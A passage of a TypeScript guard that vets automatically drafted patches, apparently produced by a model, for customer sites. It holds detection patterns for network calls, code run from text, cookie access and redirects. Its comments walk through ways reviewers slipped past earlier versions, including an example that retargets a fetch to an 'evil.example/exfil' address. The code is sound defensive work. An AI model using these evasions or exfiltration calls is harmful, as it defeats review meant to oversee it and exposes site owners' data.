 *     malicious if `url`'s OWN assignment sits on a line the patch does not touch.
 *   - RE-ENABLING DEAD CODE: uncommenting an existing forbidden line is an edit, not an addition, and
 *     resolves the same way the "edit an existing line" case does elsewhere in this file.
 * A smarter scanner could close any ONE of these and open the next; a person reading a draft PR closes
 * all of them at once, which is why that review is the control and this file is the cheap first pass.
 *
 * Residual fix, item 2a — four patterns a reviewer's evasions found missing: `document.createElement`
 * builds a tag the `<script\b` check never sees; a BARE `Function(...)` call runs a string as code the
 * same way `new Function` does; `location.assign`/`location.replace`, and `location.href` with no
 * `window.` prefix, redirect the same as `window.location = ...`; and a computed member access whose
 * key is built rather than a fixed string (`window['fe' + 'tch']`) reaches the same globals as a plain
 * property access while a name check on the literal text would miss it. The last entry is broader than
 * any single global: any scheme-looking `://` a fix adds, not only http(s)/ws(s).
 *
 * Residual fix round 3, item 4 — every `what` below is plain English: no bare identifier in parentheses
 * (`(fetch)`, `(new Function)`, `(import)`), and the three "not fixed text" cases say "built at run
 * time" instead of naming the mechanism. Several patterns now share one `what` (all three network calls
 * read "a network call"; `eval`/`new Function`/`Function(` all read "code run from text") — the owner
 * needs to know THAT something reaches the network, not which browser API does it.
 */
const FORBIDDEN_ADDITIONS: ReadonlyArray<{ re: RegExp; what: string }> = [
  { re: /\b(?:https?|wss?):\/\//i, what: 'a web address' },
  { re: /["'`=(]\s*\/\/[a-z0-9-]+(?:\.[a-z0-9-]+)+/i, what: 'a web address' },
  // Residual fix, item 2a: any other scheme (`ftp://`, `file://`, a made-up one) is the same class of
  // exfiltration or navigation target as http(s)/ws(s), just spelled differently.
  { re: /:\/\//, what: 'a web address' },
  { re: /\bfetch\s*\(/, what: 'a network call' },
  { re: /\bXMLHttpRequest\b/, what: 'a network call' },
  { re: /\bsendBeacon\b/, what: 'a network call' },
  { re: /<script\b/i, what: 'a script tag' },
  // Residual fix, item 2a: `document.createElement('script')` builds the same element the tag check
  // above catches only when it is already written as markup.
  { re: /createElement\s*\(\s*['"`]script/i, what: 'a script element created in code' },
  { re: /\beval\s*\(/, what: 'code run from text' },
  { re: /\bnew\s+Function\b/, what: 'code run from text' },
  // Residual fix, item 2a: `Function(...)` runs a string as code with no `new` at all.
  { re: /\bFunction\s*\(/, what: 'code run from text' },
  { re: /\bdocument\s*\.\s*cookie\b/, what: 'a read or write of cookies' },
  { re: /\b(?:local|session)Storage\s*\.\s*setItem\s*\(\s*(?!(["'])[^"'\\]*\1\s*,)/, what: 'a storage write using a name built at run time' },
  { re: /\b(?:local|session)Storage\s*\[(?!\s*(["'])[^"'\\]*\1\s*\])[^=]*\]\s*=(?!=)/, what: 'a storage write using a name built at run time' },
  { re: /\bimport\s*\(\s*(?!(["'])[^"'\\]*\1\s*\))/, what: 'code loaded from an address built at run time' },
  { re: /\bwindow\s*\.\s*location(?:\s*\.\s*href)?\s*=(?!=)/, what: 'a redirect' },
  // Residual fix, item 2a: the same redirect written without the `window.` prefix, or through
  // `.assign(...)`/`.replace(...)` instead of an assignment.
  { re: /\blocation\s*(\.\s*(href|assign|replace)\b|=)/, what: 'a redirect' },
  // Residual fix, item 2a: a computed lookup on one of the globals a fix has no reason to reach
  // dynamically, whose key is not a plain string literal — `window['fe' + 'tch']` reaches the same
  // `fetch` the name check above catches only when it is spelled out.
  { re: /\b(?:window|globalThis|self|document)\s*\[\s*(?!(["'])[^"'\\]*\1\s*\])/, what: 'a way of reaching page code by a name built at run time' },
];

/**
 * Residual fix round 2 (CRITICAL regression, controller's ruling — reverses item 2b) — back to
 * LINE-based, after the re-review proved the multiset-across-the-whole-file comparison this file
 * carried briefly was itself bypassable.
 *
 * Item 2b's reasoning was sound as far as it went — comparing matched TEXT rather than whole lines
 * stops an edit to unrelated text on an already-forbidden line from re-triggering a block — but the
 * matched text for nearly every pattern here is a short fixed literal: `fetch(`, `https://`, `://`,
 * `window[`. Two exploits follow directly from that:
 *
 *   RETARGET IN PLACE. `fetch('https://api.example.com/x')` rewritten to
 *   `fetch('https://evil.example/exfil?d=' + …)` changes neither `fetch(`'s count nor `https://`'s —
 *   both are 1 before and 1 after — so the multiset saw nothing new and returned `allow`.
 *
 *   REMOVE ONE, ADD ONE. Deleting a benign `fetch(...)` elsewhere while adding a different, malicious
 *   `fetch(...)` elsewhere leaves the file's total `fetch(` count unchanged, so the same comparison
 *   again returned `allow`.
 *
 * There is no text-level signal that tells "this exact call is genuinely new" from "this line already
 * reached the network and the patch only changed what it sends, or moved which line does it" — a
 * smarter match-text extractor would still be a literal an attacker chooses around, the same way `what`
 * itself is fixed. Rather than keep narrowing a comparison that keeps re-opening the same hole, this
 * fails CLOSED: an added line's INDEX is computed by the multiset difference of TRIMMED lines (a line
 * already in `before`, moved or re-indented, is still not new — see the test below), and ANY added line
 * containing ANY forbidden pattern refuses the patch, whether the pattern is on a brand-new line or one
 * the patch only edited elsewhere. The cost item 2b tried to avoid is real — `.catch(() => null)` added
 * to an existing `fetch(...)` line, or `?.` added beside an existing `https://` literal, both refuse
 * again — but it is the honest cost of a check that cannot tell edit from addition, not a defect: the
 * reason says so in plain words and points at the door that is still open (`error-fix-guard.test.ts`'s
 * `CANNOT_DRAFT_AUTOMATICALLY`).
 *
 * Residual fix round 3, item 1 — a regression THIS revert itself introduced: matching each added line
 * as an ISOLATED STRING meant a call split across a newline — `fetch` on one line, `(...)` on the
 * next — matched no single line whole, so it passed every pattern that needs both halves. `\s*`/`\s+` in
 * every pattern here already matches a newline; the isolation was the bug, not the patterns. So the
 * multiset now decides only WHICH LINE NUMBERS of `after` are added (`addedLineIndices`), and each
 * pattern runs with the `g` flag over the WHOLE `after` text; a match refuses the patch when its span
 * touches ANY added line, whether the match sits on one line or crosses several.
 */

/** One line of `after` as a half-open character range `[start, end)`, in `after.split(/\r?\n/)` order —
 *  used to map a whole-text match's offset back to the line(s) it falls on. */
interface LineSpan {
  start: number;
  end: number;
}

function lineSpans(text: string): LineSpan[] {
  const spans: LineSpan[] = [];
  const boundary = /\r?\n/g;
  let start = 0;
  let m: RegExpExecArray | null;
  while ((m = boundary.exec(text))) {
    spans.push({ start, end: m.index });
    start = m.index + m[0].length;
  }
  spans.push({ start, end: text.length });
  return spans;
}

/** Which line INDICES of `after` (into `lineSpans(after)`) a trimmed-line multiset says are new
 *  relative to `before` — a line already in `before`, moved or re-indented, is still not new. */
function addedLineIndices(before: string, afterLines: string[]): Set<number> {
  const had = new Map<string, number>();
  for (const line of before.split(/\r?\n/)) had.set(line.trim(), (had.get(line.trim()) ?? 0) + 1);
  const added = new Set<number>();
  afterLines.forEach((line, i) => {
    const t = line.trim();
    const left = had.get(t) ?? 0;
    if (left > 0) had.set(t, left - 1);
    else if (t !== '') added.add(i);
  });
  return added;
}

/** The line index a character offset falls on, by binary search over sorted, non-overlapping spans. */
function lineAt(spans: LineSpan[], offset: number): number {
  let lo = 0;
  let hi = spans.length - 1;
  while (lo < hi) {
    const mid = (lo + hi) >> 1;
    if (offset <= spans[mid]!.end) hi = mid;
    else lo = mid + 1;
  }
  return lo;
}

/** Each forbidden thing a line the patch WRITES carries, once, with the text that matched. Matches the
 *  whole file so a pattern can span a newline; counts only if the match touches a line `after` adds. */
function forbiddenAdditions(before: string, after: string): Array<{ what: string; evidence: string }> {
  const spans = lineSpans(after);
  const afterLines = spans.map((s) => after.slice(s.start, s.end));
  const addedIdx = addedLineIndices(before, afterLines);
  if (addedIdx.size === 0) return [];

  const touchesAdded = (start: number, end: number): boolean => {
    const from = lineAt(spans, start);
    // `end` is exclusive; a zero-width match still touches the line it starts on.
    const to = lineAt(spans, Math.max(start, end - 1));
    for (let i = from; i <= to; i++) if (addedIdx.has(i)) return true;
    return false;
  };

  const found = new Map<string, string>();
  for (const { re, what } of FORBIDDEN_ADDITIONS) {
    if (found.has(what)) continue;
    const global = new RegExp(re.source, re.flags.includes('g') ? re.flags : `${re.flags}g`);
    for (const m of after.matchAll(global)) {
      if (touchesAdded(m.index!, m.index! + m[0].length)) {
        found.set(what, m[0].slice(0, 80));
        break;
      }
    }
  }
  return [...found].map(([what, evidence]) => ({ what, evidence }));
}

/** Task 16 — whether `error-fix` could ever write this path: the two path checks `guardPatch` runs
 *  first, exported so the draft never looks up, or shows a model, a file the guard would refuse. */
export function errorFixMayTouch(path: string): boolean {
  const p = normalisePath(path);
  return p !== null && pathAllowed(p) && FIX_RULES['error-fix']!.paths.some((re) => re.test(p));
}

function maskTags(html: string, tag: RegExp): { masked: string; tags: string[] } {
  const tags: string[] = [];
  const masked = html.replace(new RegExp(tag.source, tag.flags), (m) => {
    tags.push(m);
    return MASK;
  });
  return { masked, tags };
}

/**
 * The comparable form: trailing spaces dropped and blank lines removed, and
 * NOTHING else. v2 collapsed every run of whitespace, which is how a newline
 * moved inside an inline script body compared equal to the version without
 * it. Line structure is meaning inside <pre>, <textarea> and a script body.
 */
function comparable(text: string): string {
  return text
    .split('\n')
    // `\r` too: on a CRLF document the inserted tag's own line left a bare
    // carriage return behind after the mask was removed, and every legitimate
    // canonical on a CRLF file was refused for "changing the page as well".
    .map((line) => line.replace(/[ \t\r]+$/, ''))
    .filter((line) => line !== '')
    .join('\n');
}

/**
 * Whether a canonical href belongs to the site the finding came from.
 *
 * Not `URL.origin` equality. The two commonest reasons to add a canonical at
 * all are an http page pointing at its https self and a www page pointing at
 * its apex (or the reverse), and comparing origins refuses both — which would
 * refuse the rule's main use case. Scheme is ignored beyond requiring http(s),
 * a leading `www.` is ignored, and a trailing dot on the host is ignored.
 */
function sameSite(href: string, expectOrigin: string): boolean {
  const host = (value: string): string | null => {
    try {
      const u = new URL(value);
      if (u.protocol !== 'http:' && u.protocol !== 'https:') return null;
      // CVL-215: `expectOrigin` is a `URL.origin` and CARRIES a port; this
      // compared hostnames only, so `http://localhost:3000` accepted a
      // canonical to `http://localhost:4000`. Nonsense in production and
      // exactly the shape a tenant record takes in development. `u.port` is
      // the empty string for a scheme's default port, so http:80 and
      // https:443 still compare equal — which is what keeps the http->https
      // upgrade this function exists for.
      const name = u.hostname.replace(/\.$/, '').replace(/^www\./i, '').toLowerCase();
      return u.port ? `${name}:${u.port}` : name;
    } catch {
      return null;
    }
  };
  const a = host(href);
  const b = host(expectOrigin);
  return a !== null && b !== null && a === b;
}

/**
 * Whether two tags differ ONLY by this rule's one attribute — added at a
 * point, or rewritten where it already stood.
 *
 * CVL-215: this was `now.replace(attr, '') !== wasThere.replace(attr, '')`,
 * and `String.replace` with a non-global regex removes only the FIRST match.
 * The two residues then compared EQUAL when the attribute moved, so an `alt`
 * rewritten and relocated to the front of a tag was allowed while an `alt`
 * added with the other attributes reordered was blocked — the same edit
 * landing two different ways. Both are refused now, which is the tighter of
 * the two: this rule adds or rewrites one attribute and leaves everything
 * else exactly where it was. Normalising attribute order instead would
 * loosen a control to make an inconsistency consistent.
 *
 * `attr` never carries the `g` flag (314 pins it), so `exec` starts at 0.
 */
function sameApartFromAttribute(before: string, after: string, attr: RegExp): boolean {
  const hit = attr.exec(after);
  if (!hit) return false;
  const head = after.slice(0, hit.index);
  const tail = after.slice(hit.index + hit[0].length);
  const was = attr.exec(before);
  // Added: the tag without its new attribute must be the tag as it was.
  if (!was) return head + tail === before;
  // Rewritten: in place, so the text on each side of it has not moved.
  return before.slice(0, was.index) === head && before.slice(was.index + was[0].length) === tail;
}

function firstDifference(a: string, b: string): string {
  let i = 0;
  while (i < a.length && i < b.length && a[i] === b[i]) i++;
  return (b.slice(i, i + 160) || a.slice(i, i + 160)).trim();
}

function checkTagRule(
  path: string,
  before: string,
  content: string,
  rule: TagRule,
  ruleId: string,
  violations: GuardViolation[],
  expectOrigin?: string,
): void {
  const b = maskTags(before, rule.tag);
  const c = maskTags(content, rule.tag);

  if (rule.inserts) {
    const existing = declaresCanonical(before);
    if (existing) {
      violations.push({
        path,
        reason: `${ruleId} only adds to a page that has none, and this one already declares a canonical`,
        evidence: existing.slice(0, 160),
      });
      return;
    }
    if (b.tags.length > 0) {
      violations.push({
        path,
        reason: `${ruleId} only adds to a page that has none, and this one already has ${b.tags.length}`,
        evidence: b.tags[0]!.slice(0, 160),
      });
      return;
    }
    if (c.tags.length < 1 || c.tags.length > rule.maxEdits) {
      violations.push({
        path,
        reason: `the patch inserts ${c.tags.length} tag(s); this rule inserts between 1 and ${rule.maxEdits}`,
        evidence: path,
      });
      return;
    }
    // A canonical pointing off-site tells Google the customer's page is a copy
    // of someone else's, and the code below calls that the most damaging
    // single edit this rule can make. So the origin check is NOT optional:
    // without one there is nothing to compare against, and the party that
    // supplies the patch is the party that supplies the URL it comes from — a
    // single unparseable `source.url` used to switch the check off entirely.
    if (!expectOrigin) {
      violations.push({
        path,
        reason:
          `${ruleId} inserts a link that redirects search engines, so it needs the page's own ` +
          `address to check against, and this finding carried none`,
        evidence: path,
      });
      return;
    }
    for (const tag of c.tags) {
      const href = /href=["']([^"']+)["']/i.exec(tag)?.[1] ?? '';
      if (!sameSite(href, expectOrigin)) {
        violations.push({
          path,
          reason: `the canonical points at ${href}, which is not this site (${expectOrigin})`,
          evidence: tag.slice(0, 160),
        });
        return;
      }
    }

    const badPoint = insertionPointIsSound(c.masked, MASK);
    if (badPoint) {
      violations.push({
        path,
        reason: `the tag is inserted ${badPoint}, which is not where a canonical belongs`,
        evidence: badPoint,
      });
      return;
    }

    // Everything that is not the inserted tag must be identical. The mask is
    // removed only here, and only because the tag genuinely is new.
    const rest = comparable(c.masked.split(MASK).join(''));
    if (rest !== comparable(before)) {
      violations.push({
        path,
        reason: `the patch changes the page as well as inserting the tag ${ruleId} adds`,
        evidence: firstDifference(comparable(before), rest),
      });
    }
    return;
  }

  // THE CONTROL. Masks stay in place, so a tag's POSITION is compared too, and
  // whitespace is not collapsed. An <iframe>, a <base href>, a meta refresh, a
  // credential form — none has to be recognised as dangerous. They only have
  // to fail to be absent.
  if (comparable(b.masked) !== comparable(c.masked)) {
    violations.push({
      path,
      reason: `the patch changes the page outside the tags ${ruleId} may touch (it ${rule.does})`,
      evidence: firstDifference(comparable(b.masked), comparable(c.masked)),
    });
    return;
  }

  let edits = 0;
  for (let i = 0; i < b.tags.length; i++) {
    const wasThere = b.tags[i]!;
    const now = c.tags[i]!;
    if (wasThere === now) continue;
    edits += 1;
    // The only permitted difference is this rule's one attribute — added, or
    // rewritten. Rewriting matters: replacing a useless `alt="image"` with a
    // real description is the commonest image-alt fix there is, and v2 could
    // not express it.
    const attr = rule.attribute;
    if (!attr.test(now) || !sameApartFromAttribute(wasThere, now, attr)) {
      violations.push({
        path,
        reason: !attr.test(now)
        ? `the patch REMOVES the attribute ${ruleId} exists to add (it ${rule.does})`
        : `the patch changes a tag beyond the attribute ${ruleId} adds (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }
    // CVL-151. Reached only once the tag is otherwise identical, which is
    // exactly when the generic check has nothing left to say and the value is
    // the only thing that moved.
    // `attr` must never carry the `g` flag: `exec` after `test` would resume
    // from `lastIndex` and could return null, silently skipping the check
    // below. Every rule builds it with `'i'` alone and 314 pins that, because
    // a control that stops running without failing is the shape this whole
    // file exists to refuse. The `undefined` branch is what TypeScript needs
    // and what would catch it if the pin were ever removed.
    const written = attr.exec(now)?.[0];
    if (rule.valueAllowed && written !== undefined && !rule.valueAllowed.test(written)) {
      violations.push({
        path,
        // Wording matters here because it reaches a reviewer: the old text
        // ("writes an <rule> value...") was both ungrammatical and wrong for a
        // patch that wrote the attribute with NO value at all, which this
        // rejects too.
        reason: `the patch writes the ${ruleId} attribute in a form this rule never produces (it ${rule.does})`,
        evidence: written.trim().slice(0, 160),
      });
    }
  }
  if (edits === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
  } else if (edits > rule.maxEdits) {
    violations.push({
      path,
      reason: `the patch rewrites ${edits} tags; this rule rewrites at most ${rule.maxEdits}`,
      evidence: path,
    });
  }
}

/** Captures an attribute's value across the three quote styles HTML permits. */
const ATTR_VALUE_CAPTURE = (name: string) =>
  new RegExp(`\\s${name}\\s*=\\s*(?:"([^"]*)"|'([^']*)'|([^\\s>]+))`, 'i');

/**
 * CVL-93 — the same masking control as `checkTagRule`, plus a check that
 * check does not need: WHAT the value became, not just THAT nothing else did.
 * `https-upgrade` is the only rule that changes an attribute's VALUE rather
 * than adding or rewriting it wholesale, and a value is where a redirect
 * lives — the canonical rule's `sameSite`/`expectOrigin` check exists for the
 * identical reason, applied here to `href` instead of a `<link>`.
 */
function checkAttrUpgradeRule(
  path: string,
  before: string,
  content: string,
  rule: AttrUpgradeRule,
  ruleId: string,
  violations: GuardViolation[],
  expectOrigin: string | undefined,
): void {
  const b = maskTags(before, rule.tag);
  const c = maskTags(content, rule.tag);

  if (comparable(b.masked) !== comparable(c.masked)) {
    violations.push({
      path,
      reason: `the patch changes the page outside the tags ${ruleId} may touch (it ${rule.does})`,
      evidence: firstDifference(comparable(b.masked), comparable(c.masked)),
    });
    return;
  }

  const valueOf = ATTR_VALUE_CAPTURE('href');
  let edits = 0;
  for (let i = 0; i < b.tags.length; i++) {
    const wasThere = b.tags[i]!;
    const now = c.tags[i]!;
    if (wasThere === now) continue;
    edits += 1;

    const oldMatch = valueOf.exec(wasThere);
    const newMatch = valueOf.exec(now);
    valueOf.lastIndex = 0;
    if (!oldMatch || !newMatch) {
      violations.push({
        path,
        reason: `the patch changes a tag beyond the attribute ${ruleId} rewrites (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }
    // Everything OUTSIDE the attribute's value must be byte-identical — same
    // guard `checkTagRule` applies to a whole attribute, narrowed here to the
    // value alone, since this rule's whole point is that only the value moves.
    const stripValue = (tag: string) => tag.replace(rule.attribute, (m) => m.replace(/=.*/s, '='));
    if (stripValue(wasThere) !== stripValue(now)) {
      violations.push({
        path,
        reason: `the patch changes a tag beyond the attribute ${ruleId} rewrites (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }

    const oldValue = oldMatch[1] ?? oldMatch[2] ?? oldMatch[3] ?? '';
    const newValue = newMatch[1] ?? newMatch[2] ?? newMatch[3] ?? '';
    if (!oldValue.startsWith('http://') || newValue !== `https://${oldValue.slice('http://'.length)}`) {
      violations.push({
        path,
        reason: `${ruleId} only upgrades the scheme from http:// to https://, and this patch changes more than the scheme`,
        evidence: `${oldValue} -> ${newValue}`.slice(0, 160),
      });
      continue;
    }
    if (!expectOrigin || !sameSite(newValue, expectOrigin)) {
      violations.push({
        path,
        reason: expectOrigin
          ? `the link points at ${newValue}, which is not this site (${expectOrigin})`
          : `${ruleId} rewrites a link's destination, so it needs the page's own address to check against, and this finding carried none`,
        evidence: newValue.slice(0, 160),
      });
    }
  }
  if (edits === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
  } else if (edits > rule.maxEdits) {
    violations.push({
      path,
      reason: `the patch rewrites ${edits} tags; this rule rewrites at most ${rule.maxEdits}`,
      evidence: path,
    });
  }
}

/**
 * Line rules for the two formats with no tags to mask. ORDER IS PART OF IT: a
 * reviewer moved `Disallow: /private` out of the wildcard group and into
 * Googlebot's while removing the catastrophic line, and v2's order-free
 * multiset saw a legal edit. The untouched lines must appear in the same
 * SEQUENCE in both versions, not merely be present in both.
 */
function checkLineRule(
  path: string,
  before: string,
  content: string,
  rule: LineRule,
  violations: GuardViolation[],
  expectOrigin?: string,
  budget?: DiffBudget,
): void {
  const lines = (text: string) => text.split('\n').map((l) => l.trim()).filter((l) => l !== '');
  const b = lines(before);
  const c = lines(content);

  // A real longest-common-subsequence, not a positional walk over a multiset.
  // The first attempt mis-assigned repeated lines: a pretty-printed sitemap
  // carries `<url>` on many lines, so adding one entry made the FIRST `<url>`
  // look like the addition and everything after it look reordered.
  const MAX_LINES = 5000;
  if (b.length > MAX_LINES || c.length > MAX_LINES) {
    violations.push({
      path,
      reason: `the file is longer than ${MAX_LINES} lines, which this guard will not diff`,
      evidence: path,
    });
    return;
  }

  // CVL-215 — the cost is the PRODUCT, and only each side was bounded.
  // 4999x5000 measured at 845ms and ~192MB, synchronously, on a file size the
  // untrusted producer chooses.
  //
  // Trim the common prefix and suffix first. Every fix these rules produce is
  // a change in one place, so this normally leaves nothing to diff at all: a
  // sitemap append is 17 million cells before the trim and none after. It is
  // safe for an LCS — a trimmed line is identical on both sides, so it can
  // appear in neither `added` nor `removed`, and the `moved` check below is
  // unaffected.
  let lo = 0;
  while (lo < b.length && lo < c.length && b[lo] === c[lo]) lo++;
  let hi = 0;
  while (hi < b.length - lo && hi < c.length - lo && b[b.length - 1 - hi] === c[c.length - 1 - hi]) hi++;
  const bs = b.slice(lo, b.length - hi);
  const cs = c.slice(lo, c.length - hi);

  // What is left is the span between the first and last difference, and THAT
  // is what gets bounded. The ceiling is deliberate and named: a patch whose
  // changes sit more than ~1,200 lines apart is refused rather than diffed.
  // No rule registered today produces one — `sitemap-line` appends and
  // `robots-disallow` moves at most three lines — and refusing is the right
  // way for a guard to be wrong.
  const cells = (bs.length + 1) * (cs.length + 1);
  if (cells > MAX_DIFF_CELLS) {
    violations.push({
      path,
      reason: 'the changes in this file are too far apart in the file for this guard to diff',
      evidence: path,
    });
    return;
  }
  // And a per-file bound alone still let one verdict pay it once per file:
  // three sitemaps at the cap was ~2.5s and ~0.5GB in a single call.
  if (budget) {
    budget.cells -= cells;
    if (budget.cells < 0) {
      violations.push({
        path,
        reason: 'this verdict has already spent what this guard will spend on diffing one patch',
        evidence: path,
      });
      return;
    }
  }

  const w = cs.length + 1;
  const lcs = new Int32Array(cells);
  for (let x = bs.length - 1; x >= 0; x--) {
    for (let y = cs.length - 1; y >= 0; y--) {
      lcs[x * w + y] = bs[x] === cs[y]
        ? lcs[(x + 1) * w + y + 1]! + 1
        : Math.max(lcs[(x + 1) * w + y]!, lcs[x * w + y + 1]!);
    }
  }
  const added: string[] = [];
  const removed: string[] = [];
  let i = 0;
  let j = 0;
  while (i < bs.length && j < cs.length) {
    if (bs[i] === cs[j]) {
      i++;
      j++;
    } else if (lcs[(i + 1) * w + j]! >= lcs[i * w + j + 1]!) {
      removed.push(bs[i++]!);
    } else {
      added.push(cs[j++]!);
    }
  }
  while (i < bs.length) removed.push(bs[i++]!);
  while (j < cs.length) added.push(cs[j++]!);

  // An LCS preserves order by construction, so a line that MOVED shows up as
  // both added and removed rather than as a silent relocation. That is how a
  // reviewer walked `Disallow: /private` from the wildcard group into
  // Googlebot's while removing the catastrophic line.
  const moved = added.filter((l) => removed.includes(l));
  if (moved.length > 0) {
    violations.push({
      path,
      reason: 'the patch moves a line it did not add or remove',
      evidence: moved[0]!.slice(0, 160),
    });
    return;
  }
  if (added.length === 0 && removed.length === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
    return;
  }

  const check = (ls: string[], allowed: RegExp[], max: number, dir: 'adds' | 'removes') => {
    if (ls.length > max) {
      violations.push({
        path,
        // CVL-215: the max carried no unit, and beside "it adds a URL to the
        // sitemap" that read as 250 URLs. `maxAdded` counts LINES, and a
        // pretty-printed entry spends three or four of them, so the real
        // ceiling is about a third of what the sentence implied. This is the
        // ticket's second option — say lines in the copy — taken over
        // counting entries deliberately: the number is a security bound on a
        // guard, and loosening a bound to fix a wording defect is the larger
        // change of the two.
        reason: `the patch ${dir} ${ls.length} lines; this rule ${dir} at most ${max} lines (it ${rule.does})`,
        evidence: ls[0] ?? '',
      });
      return;
    }
    for (const line of ls) {
      if (allowed.some((re) => re.test(line))) continue;
      violations.push({
        path,
        reason: `the patch ${dir} a line this rule does not produce (it ${rule.does})`,
        evidence: line.slice(0, 160),
      });
    }
  };
  check(added, rule.added, rule.maxAdded, 'adds');
  check(removed, rule.removed, rule.maxRemoved, 'removes');

  // A sitemap entry pointing off-site is the same class of edit as an off-site
  // canonical, and it was accepted unchecked: a reviewer added a competitor's
  // URL to a customer's sitemap and the shape check was satisfied.
  for (const line of added) {
    // Same class of edit either way: a `<loc>` in a sitemap.xml body, or a
    // `Sitemap:` directive in robots.txt (CVL-93) — both point somewhere, and
    // an off-site target is the same hole either format lets through.
    const loc = /<loc>\s*([^<\s]+)\s*<\/loc>/i.exec(line)?.[1] ?? /^Sitemap:\s*(\S+)$/i.exec(line)?.[1];
    if (!loc) continue;
    if (!expectOrigin || !sameSite(loc, expectOrigin)) {
      violations.push({
        path,
        reason: expectOrigin
          ? `the sitemap entry points at ${loc}, which is not this site (${expectOrigin})`
          : 'a sitemap entry needs the site it belongs to, and this finding carried none',
        evidence: line.slice(0, 160),
      });
    }
  }
}

/**
 * Content rules need no `before` -- a brand-new page has none to diff, and
 * that is the expected case, not a degraded one. What travels instead is a
 * scan for markup a markdown pipeline could still execute: content-loop's own
 * four gates (brief/slop/citation/fidelity) verify the FACTS; this is the
 * only check standing between attacker-influenceable citation text and a live
 * repo, the same seam CVL-88 exists for.
 */
const DANGEROUS_MARKUP = /<script\b|<iframe\b|\son[a-z]+\s*=\s*["']|javascript:/i;

function checkContentRule(path: string, content: string, rule: ContentRule, violations: GuardViolation[]): void {
  const match = DANGEROUS_MARKUP.exec(content);
  if (match) {
    violations.push({
      path,
      reason: `the content carries markup this rule never publishes (it ${rule.does})`,
      evidence: match[0].slice(0, 160),
    });
  }
}

/**
 * Task 16 — added plus removed lines between two versions of a file, or null when the span between
 * the first and last difference is too wide to diff inside `checkLineRule`'s own ceilings.
 *
 * Lines are compared EXACTLY — not trimmed, blank lines kept — because this counts code, where an
 * indentation change is a change, and a count that ignored 200 added blank lines is not a ceiling. Only
 * the longest common subsequence's LENGTH is needed, so two rows of it are kept rather than the matrix.
 */
function changedLineCount(before: string, after: string, budget: DiffBudget): number | null {
  const b = before.split('\n');
  const c = after.split('\n');
  let lo = 0;
  while (lo < b.length && lo < c.length && b[lo] === c[lo]) lo++;
  let hi = 0;
  while (hi < b.length - lo && hi < c.length - lo && b[b.length - 1 - hi] === c[c.length - 1 - hi]) hi++;
  const bs = b.slice(lo, b.length - hi);
  const cs = c.slice(lo, c.length - hi);
  const cells = (bs.length + 1) * (cs.length + 1);
  budget.cells -= cells;
  if (cells > MAX_DIFF_CELLS || budget.cells < 0) return null;
  let prev = new Int32Array(cs.length + 1);
  let row = new Int32Array(cs.length + 1);
  for (let x = 1; x <= bs.length; x++) {
    for (let y = 1; y <= cs.length; y++) {
      row[y] = bs[x - 1] === cs[y - 1] ? prev[y - 1]! + 1 : Math.max(prev[y]!, row[y - 1]!);
    }
    [prev, row] = [row, prev];
  }
  const common = prev[cs.length]!;
  return bs.length - common + (cs.length - common);
}

/**
 * Judge one candidate patch under one registered rule.
 *
 * Pure and deterministic — no clock, no network, no filesystem — so a verdict
 * is reproducible from the patch alone, which is what makes it defensible when
 * an owner asks why we refused.
 */
export function guardPatch(
  ruleId: string,
  files: GuardedPatchFile[],
  /** The origin of the page the finding was made against. When given, a
   * canonical must point at it. */
  expectOrigin?: string,
  /** Task 16 — `error-fix` only: the files the error's stack names that exist in the repository. The
   * one rule whose paths are per call; every other rule ignores this. */
  framePaths?: readonly string[],
): GuardVerdict {
  const violations: GuardViolation[] = [];
  const notes: string[] = [];
  const rule = FIX_RULES[ruleId];
  const verdict = (tier: GuardTier): GuardVerdict => ({
    ruleId,
    allowed: tier === 'allow',
    tier,
    violations,
    notes,
  });

  if (!rule) {
    violations.push({
      path: '',
      reason: `"${ruleId}" is not a registered fix rule, so nothing may be proposed under it`,
      evidence: ruleId,
    });
    return verdict('block');
  }
  if (files.length === 0) {
    violations.push({ path: '', reason: 'the patch carries no files', evidence: '' });
    return verdict('block');
  }

  let unreadable = false;
  // CVL-215: one budget for the whole verdict, not one per file.
  const budget: DiffBudget = { cells: MAX_VERDICT_CELLS };

  // Task 16 — the stack, normalised the way every patch path is, so `./src//a.ts` names `src/a.ts`.
  const frames = new Set((framePaths ?? []).map(normalisePath).filter((p): p is string => p !== null));
  const seen = new Set<string>();
  let changed = 0;
  if (rule.kind === 'error-fix' && frames.size === 0) {
    violations.push({ path: '', reason: "the patch names no file from the error's stack, so there is nothing error-fix may change", evidence: ruleId });
    return verdict('block');
  }

  for (const f of files) {
    if (!pathAllowed(f.path)) {
      violations.push({ path: f.path, reason: 'the delivery seam forbids this path', evidence: f.path });
      continue;
    }
    const normalised = normalisePath(f.path)!;
    if (!rule.paths.some((re) => re.test(normalised))) {
      violations.push({
        path: f.path,
        reason: `outside the paths ${ruleId} may touch (it ${rule.does})`,
        evidence: f.path,
      });
      continue;
    }
    // Task 16. Before the generic unreadable path on purpose: a file with no `before` is a NEW file,
    // which this rule refuses outright rather than handing to a person as `review`.
    if (rule.kind === 'error-fix') {
      const refuse = (reason: string) => violations.push({ path: f.path, reason, evidence: f.path });
      if (!frames.has(normalised)) {
        refuse(`not one of the files named in this error's stack (${ruleId} ${rule.does})`);
      } else if (seen.has(normalised)) {
        refuse('the patch names the same file twice, so what is judged is not what would be written');
      } else if (f.before === undefined) {
        refuse(`the patch creates a new file; ${ruleId} only changes files that are already there`);
      } else if (f.content.trim() === '' && f.before.trim() !== '') {
        refuse(`the patch empties the file; ${ruleId} never deletes one`);
      } else {
        const n = changedLineCount(f.before, f.content, budget);
        if (n === null) refuse('the changes in this file are too far apart in the file for this guard to diff');
        else if (n === 0) refuse('the patch changes nothing in this file');
        else changed += n;
        // Final review, item 6: what it adds, whatever the size. Residual fix round 2: an added line and
        // an edited line that already had it are refused the same way (see the note above
        // `forbiddenAdditions`). Residual fix round 3, item 2: round 2's "already has" was false for a
        // brand-new line — the common case — so the sentence now says only what is true of both: the
        // line this fix WRITES carries it, new or edited.
        for (const { what, evidence } of forbiddenAdditions(f.before, f.content)) {
          violations.push({
            path: f.path,
